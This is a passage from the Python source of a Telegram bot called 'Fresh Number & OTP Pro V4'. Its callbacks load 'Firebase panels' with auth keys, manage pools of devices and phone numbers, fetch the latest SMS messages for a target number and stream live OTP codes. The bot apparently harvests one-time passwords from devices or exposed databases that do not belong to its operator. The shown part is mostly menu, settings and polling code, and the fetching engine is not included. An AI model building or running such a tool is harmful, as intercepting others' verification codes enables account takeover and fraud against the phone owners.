            ENGINE_LOOP.call_soon_threadsafe(sinfo["task"].cancel)
        bot.answer_callback_query(call.id, "⏹ Stream stopped!")
        send_or_edit_main_menu(chat_id)
        return

    if data == "stop_all_streams":
        for sinfo in list(ACTIVE_STREAMS.values()):
            t = sinfo.get("task")
            if t and not t.done() and ENGINE_LOOP:
                ENGINE_LOOP.call_soon_threadsafe(t.cancel)
        ACTIVE_STREAMS.clear()
        bot.answer_callback_query(call.id, "⏹ All streams stopped!")
        send_live_radar_message(chat_id, msg_id)
        return

    if data.startswith("fetch:"):
        tid = data.split(":", 1)[1]
        target = TARGET_REGISTRY.get(tid)
        if not target or not ENGINE_INSTANCE or not ENGINE_LOOP:
            bot.answer_callback_query(call.id, "⚠️ Session expired")
            return
        bot.answer_callback_query(call.id, "📩 Fetching messages...")
        try:
            report = _run_async(
                ENGINE_INSTANCE.fetch_latest_5_messages(
                    target.get("panel_entry") or target["panel"],
                    target["cid"],
                    target["phone"],
                    target.get("sms_subpath")
                ),
                timeout=15
            )
        except Exception as e:
            report = f"❌ Error: <code>{html.escape(str(e))}</code>"
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⚡ Stream Live OTP", f"stream:{tid}", "success"), ib("🔄 Next Fresh", "extract_fresh", "primary"))
        safe_send_message(chat_id, report, parse_mode="HTML", reply_markup=kb)
        return

    # ── Panels & Settings & Used ──
    if data == "add_panel":
        bot.answer_callback_query(call.id)
        set_state(user_id, step="add_panel")
        kb = types.InlineKeyboardMarkup()
        kb.add(ib("🔙 Cancel / Main Menu", "main_menu", "primary"))
        safe_send_message(
            chat_id,
            "📝 <b>Add Firebase Panels:</b>\n\n"
            "• Firebase URLs paste karein (supports <code>url|||auth_key</code> &amp; <code>?s=base64</code>)\n"
            "• Ya direct <b>.txt / .json file</b> upload karein!",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if data == "view_panels":
        bot.answer_callback_query(call.id)
        send_panels_list_message(chat_id, msg_id)
        return

    if data == "clear_panels_prompt":
        bot.answer_callback_query(call.id)
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⚠️ Yes, Clear All", "clear_panels_action", "danger"), ib("❌ Cancel", "view_panels", "primary"))
        safe_edit_or_send(chat_id, msg_id, "⚠️ <b>Delete ALL loaded panels?</b>", reply_markup=kb)
        return

    if data == "clear_panels_action":
        with DATA_LOCK:
            STORE["panels"] = []
            RANKED_DEVICES.clear()
            PREWARMED_QUEUE.clear()
        save_store()
        _sync_panels_txt_file()
        bot.answer_callback_query(call.id, "🗑 All panels cleared!")
        send_or_edit_main_menu(chat_id, msg_id)
        return

    if data == "clear_used":
        clear_used_numbers_db()
        clear_prewarm_buffer()
        bot.answer_callback_query(call.id, "🗑 Used numbers cleared!")
        send_or_edit_main_menu(chat_id, msg_id)
        return

    if data == "settings_menu":
        bot.answer_callback_query(call.id)
        send_settings_menu(chat_id, msg_id)
        return

    if data == "cycle_prewarm_target":
        choices = [10, 15, 25, 40]
        cur = STORE.get("prewarm_target", 15)
        STORE["prewarm_target"] = choices[(choices.index(cur) + 1) % len(choices)] if cur in choices else 15
        save_store()
        bot.answer_callback_query(call.id, f"⚡ Buffer set to {STORE['prewarm_target']}")
        send_settings_menu(chat_id, msg_id)
        return

    if data == "cycle_max_devs":
        choices = [50, 120, 250, 500]
        cur = STORE.get("max_devs_per_panel", 120)
        STORE["max_devs_per_panel"] = choices[(choices.index(cur) + 1) % len(choices)] if cur in choices else 120
        save_store()
        bot.answer_callback_query(call.id, f"📱 Max devs/panel: {STORE['max_devs_per_panel']}")
        send_settings_menu(chat_id, msg_id)
        return

    if data == "cycle_concurrency":
        choices = [150, 250, 400, 600]
        cur = STORE.get("concurrency", 250)
        STORE["concurrency"] = choices[(choices.index(cur) + 1) % len(choices)] if cur in choices else 250
        save_store()
        bot.answer_callback_query(call.id, f"🚀 Concurrency: {STORE['concurrency']}")
        send_settings_menu(chat_id, msg_id)
        return

    if data == "cycle_recency":
        choices = [24, 48, 72, 168]
        cur = STORE.get("recency_hours", 72)
        STORE["recency_hours"] = choices[(choices.index(cur) + 1) % len(choices)] if cur in choices else 72
        save_store()
        bot.answer_callback_query(call.id, f"🕒 Lookback: {STORE['recency_hours']}h")
        send_settings_menu(chat_id, msg_id)
        return

    if data == "toggle_online_only":
        STORE["online_only"] = not STORE.get("online_only", False)
        save_store()
        clear_prewarm_buffer()
        bot.answer_callback_query(call.id, f"💓 Online Only: {'ON' if STORE['online_only'] else 'OFF'}")
        send_settings_menu(chat_id, msg_id)
        return

    if data == "toggle_multi_stream":
        STORE["multi_stream"] = not STORE.get("multi_stream", True)
        save_store()
        bot.answer_callback_query(call.id, f"🔀 Multi-Stream: {'ON' if STORE['multi_stream'] else 'OFF'}")
        send_settings_menu(chat_id, msg_id)
        return

    if data == "toggle_auto_prewarm":
        STORE["auto_prewarm"] = not STORE.get("auto_prewarm", True)
        save_store()
        bot.answer_callback_query(call.id, f"🔁 Auto Prewarm: {'ON' if STORE['auto_prewarm'] else 'OFF'}")
        send_settings_menu(chat_id, msg_id)
        return

    bot.answer_callback_query(call.id)


# ─── RENDER HEALTH WEB SERVER ────────────────────────────────────────────────
def start_web_server():
    import http.server
    import socketserver
    port = int(os.environ.get("PORT", 8080))

    class Handler(http.server.SimpleHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.send_header("Content-type", "text/plain")
            self.end_headers()
            self.wfile.write(b"Fresh Number & OTP Pro V4 is alive and running!")

        def log_message(self, format, *args):
            return

    class ReusableTCPServer(socketserver.TCPServer):
        allow_reuse_address = True

    try:
        with ReusableTCPServer(("", port), Handler) as httpd:
            logger.info(f"Health server running on port {port}")
            httpd.serve_forever()
    except Exception as e:
        logger.warning(f"Health server notice on port {port}: {e}")


# ─── MAIN ENTRY ──────────────────────────────────────────────────────────────
if __name__ == "__main__":
    init_db()
    load_store()
    start_engine_loop()
    threading.Thread(target=start_web_server, daemon=True).start()

    print("🤖 Fresh Number & OTP Pro V4 start ho raha hai...")
    print(f"   Admin ID: {ADMIN_USER_ID}")
    print(f"   Loaded Panels: {len(STORE['panels'])} | Custom Filters: {len(STORE['custom_filters'])}")
    print(f"   Used Numbers: {len(USED_NUMBERS)} | Claimed Pool: {len(CLAIMED_POOL)}")

    try:
        bot.delete_webhook(drop_pending_updates=True)
        print("🧹 Pending Telegram updates cleared.")
    except Exception:
        try:
            bot.remove_webhook()
        except Exception:
            pass

    target_chat = CURRENT_CHAT_ID or STORE.get("last_chat_id") or ADMIN_USER_ID
    try:
        safe_send_message(
            target_chat,
            "🚀 <b>Fresh Number &amp; OTP Pro V4 Online!</b>",
            parse_mode="HTML",
            reply_markup=get_reply_keyboard()
        )
        send_or_edit_main_menu(target_chat)
    except Exception:
        pass

    while True:
        try:
            bot.infinity_polling(timeout=15, long_polling_timeout=10, skip_pending=True)
            break
        except ApiTelegramException as e:
            if getattr(e, "error_code", None) == 409:
                print("⚠️  Telegram 409 Conflict: waiting 15s for previous instance to exit...")
                time.sleep(15)
                continue
            elif getattr(e, "error_code", None) == 429:
                retry_after = getattr(e, "result_json", {}).get("parameters", {}).get("retry_after", 10)
                print(f"⚠️  Telegram Rate Limit (429)! Waiting {retry_after}s...")
                time.sleep(min(retry_after, 30))
            else:
                logger.error(f"Polling ApiTelegramException: {e}")
                time.sleep(3)
        except KeyboardInterrupt:
            save_store()
            print("\n👋 Bot stopped.")
            break
        except Exception as e:
            logger.error(f"Unexpected polling error: {e}")
            time.sleep(3)
